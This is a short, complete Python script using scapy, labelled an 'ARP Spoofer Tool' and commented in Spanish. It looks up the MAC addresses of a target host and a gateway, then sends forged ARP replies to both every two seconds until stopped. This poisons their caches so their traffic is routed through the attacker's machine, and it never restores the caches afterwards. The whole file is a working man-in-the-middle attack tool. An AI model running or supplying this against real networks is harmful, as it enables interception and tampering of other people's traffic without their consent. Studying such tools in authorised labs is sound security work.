#!/usr/bin/env python3

import argparse
import time
import scapy.all as scapy

def get_arguments():
    parser = argparse.ArgumentParser(description="ARP Spoofer Tool")
    parser.add_argument("-t", "--target", dest="ip_address", help="Target IP address to spoof", required=True)
    parser.add_argument("-g", "--gateway", dest="gateway_ip", help="Gateway IP address", required=True)
    options = parser.parse_args()
    return options

def get_mac(ip):
    """Obtener la MAC address de una IP usando ARP request"""
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0]
    
    if answered_list:
        return answered_list[0][1].hwsrc
    return None

def spoof(ip_address, spoof_ip, mac_address):
    arp_packet = scapy.ARP(op=2, psrc=spoof_ip, pdst=ip_address, hwdst=mac_address)
    scapy.send(arp_packet, verbose=False)
    print(f"[+] Spoofing {ip_address} -> {spoof_ip}")

def main():
    arguments = get_arguments()
    
    # Obtener MACs reales
    target_mac = get_mac(arguments.ip_address)
    gateway_mac = get_mac(arguments.gateway_ip)
    
    if not target_mac or not gateway_mac:
        print("[-] Error: No se pudieron resolver las direcciones MAC")
        return
    
    print(f"[+] Target MAC: {target_mac}")
    print(f"[+] Gateway MAC: {gateway_mac}\n")
    
    try:
        while True:
            spoof(arguments.ip_address, arguments.gateway_ip, target_mac)
            spoof(arguments.gateway_ip, arguments.ip_address, gateway_mac)
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n[-] Stopping ARP spoofer...")

if __name__ == "__main__":
    main()
